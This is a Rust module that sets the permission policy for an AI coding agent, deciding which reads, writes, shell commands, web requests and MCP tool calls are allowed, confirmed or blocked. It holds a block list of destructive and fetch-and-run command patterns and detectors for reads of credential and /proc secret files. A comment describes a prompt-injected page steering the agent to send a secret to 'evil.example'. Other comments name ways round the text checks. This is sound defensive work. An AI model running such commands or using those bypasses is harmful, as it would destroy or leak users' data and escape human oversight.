//! Permission policy: decides whether a tool call may run, must be
//! confirmed by the user, or is blocked.
//!
//! Order of checks for each operation:
//! 1. `deny` rules from settings → blocked.
//! 2. Hard prompts that nothing can pre-approve: secret files, writes
//!    outside the workspace or into `.git`, destructive or chained commands.
//! 3. `allow` rules, session grants ("always"), or `--yes` → allowed.
//! 4. Otherwise ask, offering to remember the answer.

use std::collections::HashSet;
use std::sync::{Arc, Mutex, MutexGuard, OnceLock, PoisonError};
use std::path::{Path, PathBuf};

use globset::{GlobBuilder, GlobMatcher};
use regex::{Regex, RegexBuilder};
use thiserror::Error;

mod command_paths;
mod unattended;

use crate::workspace::{
    ANT_CREDENTIAL_FILES, PROC_SECRET_FILES, Workspace, ant_home, display_path, is_protected_for_write, is_secret_path,
    real_path, slash_path,
};

/// Something a tool call will do, declared by the tool before it runs.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Operation {
    Read(PathBuf),
    Write(PathBuf),
    Execute(String),
    /// This command runs without the sandbox the company set (see `ant_sandbox`). Declared beside its
    /// `Execute`, which still decides on the command itself.
    OutsideSandbox(String),
    /// A network request to this host (lowercase, no port).
    Fetch(String),
    /// A call to an MCP server's tool, by its full name
    /// (`mcp__<server>__<tool>`).
    Mcp(String),
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Verdict {
    Allow,
    Ask(Ask),
    Deny(String),
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Ask {
    /// Why confirmation is needed, shown to the user.
    pub reason: String,
    /// What "always allow" would remember; `None` means ask every time.
    pub remember: Option<Grant>,
}

/// An approval created by answering "always". It lasts for the session, or
/// longer when the grant store remembers it (see `grant_store`).
#[derive(Debug, Clone, PartialEq, Eq, Hash, serde::Serialize, serde::Deserialize)]
#[serde(tag = "kind", content = "value", rename_all = "snake_case")]
pub enum Grant {
    /// Every file edit inside the workspace.
    WriteInWorkspace,
    /// Reads anywhere under this directory.
    ReadUnder(PathBuf),
    /// Commands matching this pattern (`*` is a wildcard).
    Command(String),
    /// Requests to this host and its subdomains.
    Domain(String),
    /// This MCP tool (full name).
    McpTool(String),
}

impl Grant {
    pub fn describe(&self) -> String {
        match self {
            Self::WriteInWorkspace => "all file edits inside the workspace".to_owned(),
            Self::ReadUnder(dir) => format!("reads under {}", display_path(dir)),
            Self::Command(p) => format!("commands matching `{p}`"),
            Self::Domain(d) => format!("web requests to {d}"),
            Self::McpTool(t) => format!("the tool `{t}`"),
        }
    }
}

// ---- rules -----------------------------------------------------------------

#[derive(Debug, Error)]
pub enum RuleError {
    #[error("rule `{rule}` is not valid: {message}")]
    Invalid { rule: String, message: String },
}

#[derive(Debug, Clone)]
enum Matcher {
    Shell(Regex),
    Read(GlobMatcher),
    Write(GlobMatcher),
    Fetch(String),
    /// A server name (all its tools), `server__tool`, or `*`.
    Mcp(String),
}

/// One `allow` / `deny` rule such as `shell(cargo *)` or `write(src/**)`.
#[derive(Debug, Clone)]
pub struct Rule {
    raw: String,
    matcher: Matcher,
}

impl Rule {
    pub fn parse(raw: &str) -> Result<Self, RuleError> {
        let invalid = |message: &str| RuleError::Invalid {
            rule: raw.to_owned(),
            message: message.to_owned(),
        };
        let raw = raw.trim();
        let (kind, pattern) = raw
            .strip_suffix(')')
            .and_then(|r| r.split_once('('))
            .ok_or_else(|| {
                invalid("expected `shell(<command>)`, `read(<glob>)`, `write(<glob>)`, `fetch(<domain>)` or `mcp(<server>)`")
            })?;
        let pattern = pattern.trim();
        if pattern.is_empty() {
            return Err(invalid("the pattern inside the parentheses is empty"));
        }
        let glob = |p: &str| {
            GlobBuilder::new(p)
                .literal_separator(true)
                .case_insensitive(cfg!(windows))
                .build()
                .map(|g| g.compile_matcher())
                .map_err(|e| invalid(&format!("bad glob: {e}")))
        };
        let matcher = match kind.trim() {
            "shell" => Matcher::Shell(command_regex(pattern).map_err(|e| invalid(&e.to_string()))?),
            "read" => Matcher::Read(glob(pattern)?),
            "write" => Matcher::Write(glob(pattern)?),
            "fetch" => Matcher::Fetch(pattern.trim_start_matches("*.").to_ascii_lowercase()),
            "mcp" => Matcher::Mcp(pattern.trim_start_matches("mcp__").to_owned()),
            other => {
                return Err(invalid(&format!(
                    "unknown rule kind `{other}`; use shell, read, write, fetch or mcp"
                )));
            }
        };
        Ok(Self {
            raw: raw.to_owned(),
            matcher,
        })
    }

    pub fn as_str(&self) -> &str {
        &self.raw
    }

    fn matches(&self, op: &ResolvedOp<'_>) -> bool {
        match (&self.matcher, op) {
            (Matcher::Shell(re), ResolvedOp::Execute(cmd)) => re.is_match(cmd),
            (Matcher::Fetch(domain), ResolvedOp::Fetch(host)) => host_matches(host, domain),
            (Matcher::Mcp(pattern), ResolvedOp::Mcp(tool)) => mcp_matches(tool, pattern),
            (Matcher::Read(g), ResolvedOp::Read(p)) | (Matcher::Write(g), ResolvedOp::Write(p)) => {
                g.is_match(&p.abs) || p.rel.as_ref().is_some_and(|r| g.is_match(r))
            }
            _ => false,
        }
    }
}

/// `server` matches every tool of that server, `server__tool` one tool,
/// `*` everything. `tool` is the full `mcp__server__tool` name.
fn mcp_matches(tool: &str, pattern: &str) -> bool {
    let rest = tool.strip_prefix("mcp__").unwrap_or(tool);
    pattern == "*" || rest == pattern || rest.strip_prefix(pattern).is_some_and(|r| r.starts_with("__"))
}

/// `example.com` matches itself and its subdomains; `*` matches any host.
fn host_matches(host: &str, domain: &str) -> bool {
    domain == "*" || host == domain || host.ends_with(&format!(".{domain}"))
}

/// `*` matches anything; a trailing ` *` also matches nothing, so
/// `cargo build *` matches both `cargo build` and `cargo build --release`.
fn command_regex(pattern: &str) -> Result<Regex, regex::Error> {
    let pattern = normalize_command(pattern);
    let (body, optional_tail) = match pattern.strip_suffix(" *") {
        Some(b) => (b, true),
        None => (pattern.as_str(), false),
    };
    let mut re = String::from("^");
    re.push_str(&body.split('*').map(regex::escape).collect::<Vec<_>>().join(".*"));
    if optional_tail {
        re.push_str("(?: .*)?");
    }
    re.push('$');
    RegexBuilder::new(&re).case_insensitive(cfg!(windows)).build()
}

#[derive(Debug, Clone, Default)]
pub struct PermissionRules {
    pub allow: Vec<Rule>,
    pub deny: Vec<Rule>,
}

impl PermissionRules {
    pub fn is_empty(&self) -> bool {
        self.allow.is_empty() && self.deny.is_empty()
    }

    pub fn extend(&mut self, other: PermissionRules) {
        self.allow.extend(other.allow);
        self.deny.extend(other.deny);
    }
}

/// What the person's settings and the company's tool set say about a policy, as one value. It leaves out what
/// changes during a session (the mode, "always allow" answers, the scratch folder). A subagent gets the same
/// value as its parent, so it can never be less restricted than the agent that started it.
#[derive(Debug, Clone, Default)]
pub struct PolicyConfig {
    /// Allow and deny rules.
    pub rules: PermissionRules,
    /// Folders besides the workspace that files may be read and changed in. Only absolute paths count.
    pub extra_dirs: Vec<PathBuf>,
    /// When not empty, the only hosts web requests may reach (and their subdomains).
    pub fetch_hosts: Vec<String>,
    /// Whether the company lets the person approve a command that runs outside its sandbox. When it does not,
    /// such a command is refused.
    pub may_run_outside_sandbox: bool,
    /// Whether shell commands run inside the company's sandbox. Auto mode then asks nothing: what it would ask
    /// is allowed or refused on the spot (see `unattended`).
    pub sandboxed: bool,
}

// ---- policy ----------------------------------------------------------------

struct ResolvedPath {
    real: PathBuf,
    abs: String,
    rel: Option<String>,
}

enum ResolvedOp<'a> {
    Read(&'a ResolvedPath),
    Write(&'a ResolvedPath),
    Execute(&'a str),
    Fetch(&'a str),
    Mcp(&'a str),
}

const SHELL_OPERATORS: &[&str] = &[";", "&&", "||", "|", "`", "$(", ">", "<", "\n", "&"];

/// Commands that are asked about every time, whatever the rules say.
const DESTRUCTIVE: &[&str] = &[
    r"\brm\s+(-\S*\s+)*-\S*[rf]",
    r"\bremove-item\b.*-(recurse|force)",
    r"\b(rd|rmdir)\s+/s",
    r"\bdel\s+(/\S+\s+)*/[sfq]",
    r"\bgit\s+push\b.*(--force|-f\b|--delete|\s:)",
    r"\bgit\s+reset\s+--hard",
    r"\bgit\s+clean\s+-\S*f",
    r"\bgit\s+(checkout|restore)\s+(--\s+)?\.\s*$",
    r"\bformat(-volume)?\s+[a-z]:",
    r"\bmkfs",
    r"\bdd\s+if=",
    r"\b(shutdown|restart-computer|stop-computer|reboot)\b",
    r"\b(curl|wget|iwr|invoke-webrequest)\b.*\|\s*(sh|bash|iex|invoke-expression)",
    r"\binvoke-expression\b|\biex\b",
    r"\bchmod\s+-R\s+0?777",
    r"\bset-executionpolicy\b",
    r"\breg\s+(add|delete)\b",
    r"\bnpm\s+publish\b|\bcargo\s+publish\b",
    // Deleting, moving over and overwriting files. The prefix keeps flags such
    // as `docker run --rm` out of it.
    r"(?:^|[\s;&|(])(rm|rmdir|rd|del|erase|remove-item|mv|move|move-item|ren|rename-item)(?:\s|$)",
    r"(?:^|[\s;&|(])(set-content|clear-content|out-file|tee-object|truncate|shred)\b",
    // `-D` forces deleting an unmerged branch; `-d` (merged only) is fine, so case matters here.
    r"\bgit\s+branch\s+(-\S+\s+)*-\S*(?-i:D)",
    r"\bgit\s+stash\s+(drop|clear)\b",
];

/// "Always allow" answers given during a session. Cloning shares them.
#[derive(Debug, Clone, Default)]
pub struct SharedGrants(Arc<Mutex<HashSet<Grant>>>);

/// How much the agent may do without asking.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum PermissionMode {
    /// Ask before changing files or running commands.
    #[default]
    Default,
    /// File edits inside the workspace don't ask; commands still do.
    AcceptEdits,
    /// Read-only: changing files and running commands are refused, so the
    /// model can only investigate and propose a plan.
    Plan,
    /// Edits, commands and MCP tools go ahead without asking. Deny rules still
    /// refuse, and secrets, writes outside the workspace, `.git` and
    /// destructive commands (delete, overwrite, force-push) still ask. So does
    /// a web request to a host not yet allowed, once per host.
    Auto,
}

impl PermissionMode {
    /// How much is allowed without asking: plan < default < accept-edits < auto.
    pub fn rank(self) -> u8 {
        match self {
            Self::Plan => 0,
            Self::Default => 1,
            Self::AcceptEdits => 2,
            Self::Auto => 3,
        }
    }

    pub fn as_str(self) -> &'static str {
        match self {
            Self::Default => "default",
            Self::AcceptEdits => "accept-edits",
            Self::Plan => "plan",
            Self::Auto => "auto",
        }
    }

    pub fn parse(s: &str) -> Option<Self> {
        Some(match s.trim().to_ascii_lowercase().as_str() {
            "default" | "ask" => Self::Default,
            "accept-edits" | "acceptedits" | "edits" => Self::AcceptEdits,
            "plan" => Self::Plan,
            "auto" => Self::Auto,
            _ => return None,
        })
    }
}

#[derive(Debug, Clone)]
pub struct Policy {
    mode: PermissionMode,
    workspace: Workspace,
    rules: PermissionRules,
    /// Shared with subagents, so "always allow" covers them too.
    grants: SharedGrants,
    auto_approve: bool,
    destructive: Vec<Regex>,
    /// The session's scratch folder: read and written like the workspace.
    scratch: Option<PathBuf>,
    /// Folders besides the workspace that are read and changed like it (the person's `additional_directories`,
    /// the company's tool-set `paths`). Secrets, `.git` and the other guards still ask there.
    extra_dirs: Vec<PathBuf>,
    /// The only hosts web requests may reach (the company's tool set `network.hosts`). Empty says nothing.
    fetch_hosts: Vec<String>,
    /// See [`PolicyConfig::may_run_outside_sandbox`].
    may_run_outside_sandbox: bool,
    /// See [`PolicyConfig::sandboxed`].
    sandboxed: bool,
    /// Where programs are installed (`Program Files`). A command naming a place there is not asked about: running
    /// or reading an installed program is ordinary work, and changing anything there needs administrator rights.
    program_dirs: Vec<PathBuf>,
}

/// The folders Windows installs programs into, from the environment. Empty elsewhere.
fn program_dirs() -> Vec<PathBuf> {
    ["ProgramFiles", "ProgramFiles(x86)", "ProgramW6432"]
        .iter()
        .filter_map(std::env::var_os)
        .map(|dir| real_path(Path::new(&dir)))
        .collect()
}

impl Policy {
    pub fn new(workspace: Workspace) -> Self {
        let destructive = DESTRUCTIVE
            .iter()
            .filter_map(|p| match RegexBuilder::new(p).case_insensitive(true).build() {
                Ok(re) => Some(re),
                Err(e) => {
                    tracing::error!(pattern = p, error = %e, "built-in destructive pattern does not compile");
                    None
                }
            })
            .collect();
        Self {
            mode: PermissionMode::Default,
            workspace,
            rules: PermissionRules::default(),
            grants: SharedGrants::default(),
            auto_approve: false,
            destructive,
            scratch: None,
            extra_dirs: Vec::new(),
            fetch_hosts: Vec::new(),
            may_run_outside_sandbox: false,
            sandboxed: false,
            program_dirs: program_dirs(),
        }
    }

    /// Uses `config` from now on, all of it at once.
    pub fn apply(&mut self, config: PolicyConfig) {
        self.rules = config.rules;
        self.set_extra_dirs(&config.extra_dirs);
        self.set_fetch_hosts(&config.fetch_hosts);
        self.may_run_outside_sandbox = config.may_run_outside_sandbox;
        self.sandboxed = config.sandboxed;
    }

    /// The configuration in force, to give to another policy (a subagent's).
    pub fn config(&self) -> PolicyConfig {
        PolicyConfig {
            rules: self.rules.clone(),
            extra_dirs: self.extra_dirs.clone(),
            fetch_hosts: self.fetch_hosts.clone(),
            may_run_outside_sandbox: self.may_run_outside_sandbox,
            sandboxed: self.sandboxed,
        }
    }

    /// A host outside the list is refused, not asked about: nobody on the machine can widen what the company
    /// allows. An empty list leaves the usual asking.
    fn set_fetch_hosts(&mut self, hosts: &[String]) {
        self.fetch_hosts = hosts.iter().map(|h| h.trim().to_ascii_lowercase()).filter(|h| !h.is_empty()).collect();
    }

    /// Entries that are not absolute paths are ignored: a relative one would depend on where the program was
    /// started.
    fn set_extra_dirs(&mut self, dirs: &[PathBuf]) {
        self.extra_dirs = dirs.iter().filter(|d| d.is_absolute()).map(|d| real_path(d)).collect();
    }

    fn in_extra_dirs(&self, p: &ResolvedPath) -> bool {
        self.extra_dirs.iter().any(|d| p.real.starts_with(d))
    }

    /// Files in dir may be read and changed without asking, like the
    /// workspace's (secrets still ask).
    pub fn set_scratch(&mut self, dir: Option<PathBuf>) {
        self.scratch = dir.map(|d| real_path(&d));
    }

    pub fn scratch(&self) -> Option<&Path> {
        self.scratch.as_deref()
    }

    fn in_scratch(&self, p: &ResolvedPath) -> bool {
        self.scratch.as_ref().is_some_and(|s| p.real.starts_with(s))
    }

    pub fn workspace(&self) -> &Workspace {
        &self.workspace
    }

    pub fn set_rules(&mut self, rules: PermissionRules) {
        self.rules = rules;
    }

    pub fn rules(&self) -> &PermissionRules {
        &self.rules
    }

    pub fn auto_approve(&self) -> bool {
        self.auto_approve
    }

    pub fn mode(&self) -> PermissionMode {
        self.mode
    }

    pub fn set_mode(&mut self, mode: PermissionMode) {
        self.mode = mode;
    }

    /// `--yes`: approve everything that would normally ask *and* could be
    /// remembered. Secrets, outside writes and destructive commands still ask.
    pub fn set_auto_approve(&mut self, on: bool) {
        self.auto_approve = on;
    }

    /// `--yes` or auto mode: the same, from a flag or from the mode.
    fn approving(&self) -> bool {
        self.auto_approve || self.mode == PermissionMode::Auto
    }

    fn grants(&self) -> MutexGuard<'_, HashSet<Grant>> {
        self.grants.0.lock().unwrap_or_else(PoisonError::into_inner)
    }

    /// The session's "always allow" answers, to share with another policy.
    pub fn shared_grants(&self) -> SharedGrants {
        self.grants.clone()
    }

    /// Uses `grants` from now on (e.g. a subagent using its parent's).
    pub fn use_grants(&mut self, grants: SharedGrants) {
        self.grants = grants;
    }

    pub fn grant(&mut self, grant: Grant) {
        self.grants().insert(grant);
    }

    pub fn clear_grants(&mut self) {
        self.grants().clear();
    }

    /// The combined verdict for all operations of one tool call: any deny
    /// wins, then any ask; asks from several operations are merged.
    pub fn check_all(&self, ops: &[Operation]) -> Verdict {
        let mut asks = Vec::new();
        for op in ops {
            match self.check(op) {
                Verdict::Allow => {}
                Verdict::Deny(reason) => return Verdict::Deny(reason),
                Verdict::Ask(a) => asks.push(a),
            }
        }
        match asks.len() {
            0 => Verdict::Allow,
            1 => asks.pop().map_or(Verdict::Allow, Verdict::Ask),
            _ => Verdict::Ask(Ask {
                reason: asks.iter().map(|a| a.reason.as_str()).collect::<Vec<_>>().join("; "),
                remember: None,
            }),
        }
    }

    pub fn check(&self, op: &Operation) -> Verdict {
        let verdict = self.decide(op);
        if self.sandboxed && self.mode == PermissionMode::Auto {
            return unattended::settle(self, op, verdict);
        }
        verdict
    }

    fn decide(&self, op: &Operation) -> Verdict {
        if self.mode == PermissionMode::Plan
            && matches!(op, Operation::Write(_) | Operation::Execute(_) | Operation::OutsideSandbox(_) | Operation::Mcp(_))
        {
            return Verdict::Deny(
                "plan mode is on: files can't be changed, and commands and external tools can't be run. Finish \
                 investigating, then present your plan and wait for the user to approve it"
                    .to_owned(),
            );
        }
        match op {
            Operation::Read(p) => self.check_read(self.resolve(p)),
            Operation::Write(p) => self.check_write(self.resolve(p)),
            Operation::Execute(cmd) => self.check_command(&normalize_command(cmd)),
            Operation::OutsideSandbox(_) => self.check_outside_sandbox(),
            Operation::Fetch(host) => self.check_fetch(&host.to_ascii_lowercase()),
            Operation::Mcp(tool) => self.check_mcp(tool),
        }
    }

    /// Leaving the sandbox gives the command the person's full power (installers, administrator rights), so the
    /// person approves each one; no mode, `--yes` or rule skips that. The company may not allow it at all.
    fn check_outside_sandbox(&self) -> Verdict {
        if !self.may_run_outside_sandbox {
            return Verdict::Deny(
                "your company does not allow commands outside its sandbox. Tell the user the exact command and ask \
                 them to run it themselves in their own terminal"
                    .to_owned(),
            );
        }
        ask("runs outside the sandbox, with your full rights".to_owned(), None)
    }

    /// What an MCP tool does is decided by its server, so each tool is
    /// confirmed until the user allows it for the session or by rule.
    fn check_mcp(&self, tool: &str) -> Verdict {
        let op = ResolvedOp::Mcp(tool);
        if let Some(v) = self.denied_by(&op) {
            return v;
        }
        let granted = self.grants().iter().any(|g| matches!(g, Grant::McpTool(t) if t == tool));
        if self.allowed_by_rule(&op) || granted || self.approving() {
            return Verdict::Allow;
        }
        ask("runs a tool from an MCP server".to_owned(), Some(Grant::McpTool(tool.to_owned())))
    }

    /// Web requests can carry data out, so each new host is confirmed.
    fn check_fetch(&self, host: &str) -> Verdict {
        let op = ResolvedOp::Fetch(host);
        if let Some(v) = self.denied_by(&op) {
            return v;
        }
        if !self.fetch_hosts.is_empty() && !self.fetch_hosts.iter().any(|d| host_matches(host, d)) {
            return Verdict::Deny(format!(
                "your company's tool set lets web requests reach only: {}",
                self.fetch_hosts.join(", ")
            ));
        }
        let granted = self
            .grants()
            .iter()
            .any(|g| matches!(g, Grant::Domain(d) if host_matches(host, d)));
        // Auto mode does not cover this: a page the model was talking about can
        // tell it to request `https://evil.example/?d=<secret>`, and the host is
        // the only thing the policy sees. A new host asks once and can be
        // remembered. `--yes` still approves, for runs nobody can answer.
        if self.allowed_by_rule(&op) || granted || self.auto_approve {
            return Verdict::Allow;
        }
        ask(format!("connects to {host}"), Some(Grant::Domain(host.to_owned())))
    }

    /// The first place the command names that lies outside the workspace, the scratch folder, the extra folders
    /// and the folders programs are installed in (see `command_paths`).
    fn command_path_outside(&self, cmd: &str) -> Option<String> {
        command_paths::named_by(cmd, self.workspace.root()).into_iter().find_map(|named| {
            let resolved = self.resolve(&named.path);
            let in_program_dirs = self.program_dirs.iter().any(|d| resolved.real.starts_with(d));
            let outside = resolved.rel.is_none()
                && !self.in_scratch(&resolved)
                && !self.in_extra_dirs(&resolved)
                && !in_program_dirs;
            outside.then(|| format!("`{}`", named.token))
        })
    }

    fn resolve(&self, path: &Path) -> ResolvedPath {
        let real = real_path(path);
        ResolvedPath {
            abs: slash_path(&real),
            rel: self.workspace.relative(&real),
            real,
        }
    }

    fn denied_by(&self, op: &ResolvedOp<'_>) -> Option<Verdict> {
        self.rules
            .deny
            .iter()
            .find(|r| r.matches(op))
            .map(|r| Verdict::Deny(format!("blocked by the permission rule `{}`", r.as_str())))
    }

    fn allowed_by_rule(&self, op: &ResolvedOp<'_>) -> bool {
        self.rules.allow.iter().any(|r| r.matches(op))
    }

    fn check_read(&self, p: ResolvedPath) -> Verdict {
        let op = ResolvedOp::Read(&p);
        if let Some(v) = self.denied_by(&op) {
            return v;
        }
        if is_secret_path(&p.real) {
            return ask(format!("`{}` may contain secrets", display_path(&p.real)), None);
        }
        if p.rel.is_some() || self.in_scratch(&p) || self.in_extra_dirs(&p) || self.allowed_by_rule(&op) {
            return Verdict::Allow;
        }
        let granted = self
            .grants()
            .iter()
            .any(|g| matches!(g, Grant::ReadUnder(dir) if p.real.starts_with(dir)));
        // Auto mode does not cover this: what lies outside the folders is not what the person pointed the agent at,
        // and a file read can carry a page's or a repository's instructions into the conversation. Allowing a folder
        // once lets the agent read there for the session.
        if granted {
            return Verdict::Allow;
        }
        let dir = if p.real.is_dir() {
            p.real.clone()
        } else {
            p.real.parent().map_or_else(|| p.real.clone(), Path::to_path_buf)
        };
        ask(
            format!("reads outside the workspace ({})", display_path(self.workspace.root())),
            Some(Grant::ReadUnder(dir)),
        )
    }

    fn check_write(&self, p: ResolvedPath) -> Verdict {
        let op = ResolvedOp::Write(&p);
        if let Some(v) = self.denied_by(&op) {
            return v;
        }
        let shown = display_path(&p.real);
        if is_secret_path(&p.real) {
            return ask(format!("`{shown}` may contain secrets"), None);
        }
        if self.in_scratch(&p) {
            return Verdict::Allow;
        }
        if p.rel.is_none() && !self.in_extra_dirs(&p) {
            return ask(
                format!("writes outside the workspace ({})", display_path(self.workspace.root())),
                None,
            );
        }
        if is_protected_for_write(&p.real) {
            return ask(format!("`{shown}` is inside .git"), None);
        }
        // Lessons steer every later session, so a person confirms each one,
        // in every mode.
        if crate::lessons::is_lessons_file(&p.real) {
            return ask("saves a lesson every later session will follow".to_owned(), None);
        }
        if self.allowed_by_rule(&op)
            || self.grants().contains(&Grant::WriteInWorkspace)
            || self.mode == PermissionMode::AcceptEdits
            || self.approving()
        {
            return Verdict::Allow;
        }
        ask("changes a file".to_owned(), Some(Grant::WriteInWorkspace))
    }

    fn check_command(&self, cmd: &str) -> Verdict {
        // Deny rules also apply to each piece of a chained command and to
        // commands wrapped in `$(...)`, `bash -c`, `sudo` and the like.
        for piece in command_variants(cmd) {
            if let Some(v) = self.denied_by(&ResolvedOp::Execute(&piece)) {
                return v;
            }
        }
        if ant_home().is_some_and(|home| command_touches_ant_credentials(cmd, &home)) {
            return ask("this command reads or changes ant's own settings, which hold API keys and approvals".to_owned(), None);
        }
        if command_reads_process_secrets(cmd) {
            return ask("this command reads a process's environment, command line or memory, which can hold API keys".to_owned(), None);
        }
        if let Some(re) = self.destructive.iter().find(|re| re.is_match(cmd)) {
            tracing::debug!(pattern = re.as_str(), "command matched a destructive pattern");
            return ask("this command can delete or overwrite data".to_owned(), None);
        }
        if redirect_overwrites(cmd, !cfg!(windows)) {
            return ask("this command redirects output over a file".to_owned(), None);
        }
        // A command that names a place outside the folders can read or change it, whatever the mode. This reads
        // the command text, so a path built some other way (`cd ..; ...`, a variable) is not seen: the real
        // boundary would be the operating system's, which this does not replace.
        if !self.allowed_by_rule(&ResolvedOp::Execute(cmd)) {
            if let Some(place) = self.command_path_outside(cmd) {
                return ask(format!("this command refers to {place}, outside the workspace"), None);
            }
        }
        let chained = has_shell_operator(cmd);
        if chained {
            if self.approving() {
                return Verdict::Allow;
            }
            return ask(
                "chains or redirects commands, so it is confirmed every time".to_owned(),
                None,
            );
        }
        let op = ResolvedOp::Execute(cmd);
        let granted = self.grants().iter().any(|g| match g {
            Grant::Command(p) => command_regex(p).is_ok_and(|re| re.is_match(cmd)),
            _ => false,
        });
        if self.allowed_by_rule(&op) || granted || self.approving() {
            return Verdict::Allow;
        }
        ask("runs a command".to_owned(), suggest_pattern(cmd).map(Grant::Command))
    }
}

/// Whether a command reads `environ`, `cmdline`, `mem` or `kcore` under `/proc`.
/// The commands ant starts do not get its API key (`HIDDEN_ENV`), but a command
/// can read it from ant's own `/proc/$PPID/environ`, which is the environment
/// ant was started with. Like the other checks on command text, it does not see
/// a path built some other way (`cd /proc/$PPID; cat environ`), and not `ps e`.
fn command_reads_process_secrets(cmd: &str) -> bool {
    let norm = cmd.to_lowercase().replace('\\', "/");
    let word_char = |c: char| c.is_alphanumeric() || c == '_';
    norm.match_indices("/proc/").any(|(i, _)| {
        // The real /proc starts a path; `/srv/proc/...` or `x/proc/...` is some other folder.
        if norm[..i].chars().next_back().is_some_and(|c| word_char(c) || matches!(c, '/' | '.' | '-')) {
            return false;
        }
        let rest = &norm[i + "/proc/".len()..];
        PROC_SECRET_FILES.iter().any(|name| {
            rest.match_indices(&format!("/{name}"))
                .any(|(j, _)| !rest[j + 1 + name.len()..].starts_with(word_char))
        })
    })
}

/// Whether a command names ant's own folder in a way that reaches its
/// credential files: the folder itself (`cp -r ~/.ant x`), a glob in it, or
/// `settings.json` and the like. Other files in it (`~/.ant/skills/...`) are
/// fine. This reads the command text, so a command that builds the path
/// some other way (`cd ~/.ant; cat settings.json`) is not seen: the file
/// tools check the real path, but a shell command is only as safe as it reads.
fn command_touches_ant_credentials(cmd: &str, home: &Path) -> bool {
    let norm = cmd.to_lowercase().replace('\\', "/");
    let mut markers = vec![
        "~/.ant".to_owned(),
        "$home/.ant".to_owned(),
        "${home}/.ant".to_owned(),
        "$env:userprofile/.ant".to_owned(),
        "%userprofile%/.ant".to_owned(),
        "$env:ant_home".to_owned(),
        "%ant_home%".to_owned(),
        "$ant_home".to_owned(),
        "${ant_home}".to_owned(),
        slash_path(home).to_lowercase(),
    ];
    markers.dedup();
    let word_char = |c: char| c.is_alphanumeric() || matches!(c, '_' | '-' | '.');
    markers.iter().filter(|m| m.len() > 4).any(|m| {
        norm.match_indices(m.as_str()).any(|(i, _)| {
            let rest = &norm[i + m.len()..];
            match rest.chars().next() {
                // The folder itself, e.g. `cp -r ~/.ant backup`.
                None => true,
                Some('/') => {
                    let inner = &rest[1..];
                    inner.is_empty()
                        || inner.starts_with(|c: char| !word_char(c) && c != '/')
                        || inner.starts_with('*')
                        || ANT_CREDENTIAL_FILES
                            .iter()
                            .any(|f| inner.strip_prefix(f).is_some_and(|after| !after.starts_with(word_char)))
                }
                Some(c) => !word_char(c),
            }
        })
    })
}

fn ask(reason: String, remember: Option<Grant>) -> Verdict {
    Verdict::Ask(Ask { reason, remember })
}

/// Whether `cmd` chains, pipes, redirects or substitutes commands.
///
/// Text in single quotes is literal in bash and PowerShell, so operators
/// there don't count. In double quotes both shells still run `$(...)` and
/// (in bash) backticks, so only those count there. An unclosed quote is
/// treated as chained, to be safe.
///
/// bash also treats a backslash outside single quotes as an escape (`\"` is
/// a literal quote, `\;` a literal semicolon); PowerShell does not, so the
/// escape is only honoured where the shell tool runs bash.
fn has_shell_operator(cmd: &str) -> bool {
    has_shell_operator_with(cmd, !cfg!(windows))
}

fn has_shell_operator_with(cmd: &str, bash_escapes: bool) -> bool {
    let scan = scan_command(cmd, bash_escapes);
    scan.unsafe_syntax
        || scan
            .live
            .iter()
            .any(|&(_, c)| matches!(c, ';' | '|' | '&' | '>' | '<' | '\n'))
}

/// A command line with quoted and escaped text taken out.
struct Scan {
    /// Characters outside quotes that are not escaped, with byte offsets.
    live: Vec<(usize, char)>,
    /// Command substitution (`$(`, backtick) anywhere but single quotes, or a
    /// quote that never closes: neither can be judged, so both count as chained.
    unsafe_syntax: bool,
}

fn scan_command(cmd: &str, bash_escapes: bool) -> Scan {
    #[derive(PartialEq)]
    enum Q {
        None,
        Single,
        Double,
    }
    let mut quote = Q::None;
    let mut live = Vec::new();
    let mut unsafe_syntax = false;
    let mut chars = cmd.char_indices().peekable();
    while let Some((i, c)) = chars.next() {
        if bash_escapes && c == '\\' && quote != Q::Single {
            chars.next(); // the escaped character is literal
            continue;
        }
        match (&quote, c) {
            (Q::Single, '\'') => quote = Q::None,
            (Q::Single, _) => {}
            (Q::Double, '"') => quote = Q::None,
            (Q::Double | Q::None, '`') => unsafe_syntax = true,
            (Q::Double | Q::None, '$') if chars.peek().is_some_and(|&(_, n)| n == '(') => {
                unsafe_syntax = true;
            }
            (Q::Double, _) => {}
            (Q::None, '\'') => quote = Q::Single,
            (Q::None, '"') => quote = Q::Double,
            (Q::None, _) => live.push((i, c)),
        }
    }
    if quote != Q::None {
        unsafe_syntax = true;
    }
    Scan { live, unsafe_syntax }
}

/// Whether the command sends output over a file (`> file`, `&> file`).
/// Appending (`>>`), joining streams (`2>&1`) and discarding output
/// (`> /dev/null`, `> $null`, `> nul`) are fine.
fn redirect_overwrites(cmd: &str, bash_escapes: bool) -> bool {
    let live = scan_command(cmd, bash_escapes).live;
    let mut skip_to = 0;
    for &(i, c) in &live {
        if c != '>' || i < skip_to {
            continue;
        }
        let after = &cmd[i + 1..];
        if after.starts_with('>') {
            skip_to = i + 2;
            continue;
        }
        if after.starts_with('&') {
            continue;
        }
        let target = after
            .trim_start_matches(['|', ' ', '\t'])
            .split_whitespace()
            .next()
            .unwrap_or("")
            .trim_matches(['"', '\''])
            .to_ascii_lowercase();
        if !matches!(target.as_str(), "/dev/null" | "$null" | "nul" | "/dev/stderr" | "/dev/stdout") {
            return true;
        }
    }
    false
}

/// Words that only run the next command, so a rule about that command
/// must still see it.
const COMMAND_PREFIXES: &[&str] = &["sudo", "env", "nohup", "time", "command", "exec", "nice", "call", "builtin"];

/// What the deny rules are matched against: the command, each piece of a
/// chain, and the commands hidden in `$(...)`, `bash -c "..."`, `sudo x`,
/// `git.exe x` or `/usr/bin/git x`.
fn command_variants(cmd: &str) -> Vec<String> {
    let mut out = vec![cmd.to_owned()];
    collect_variants(cmd, 0, &mut out);
    out
}

fn collect_variants(cmd: &str, depth: usize, out: &mut Vec<String>) {
    if depth > 3 {
        return;
    }
    for piece in std::iter::once(cmd.to_owned()).chain(split_command(cmd)) {
        let piece = clean_piece(&piece);
        if piece.is_empty() {
            continue;
        }
        if let Some(inner) = shell_payload(&piece) {
            collect_variants(&inner, depth + 1, out);
        }
        if !out.contains(&piece) {
            out.push(piece);
        }
    }
}

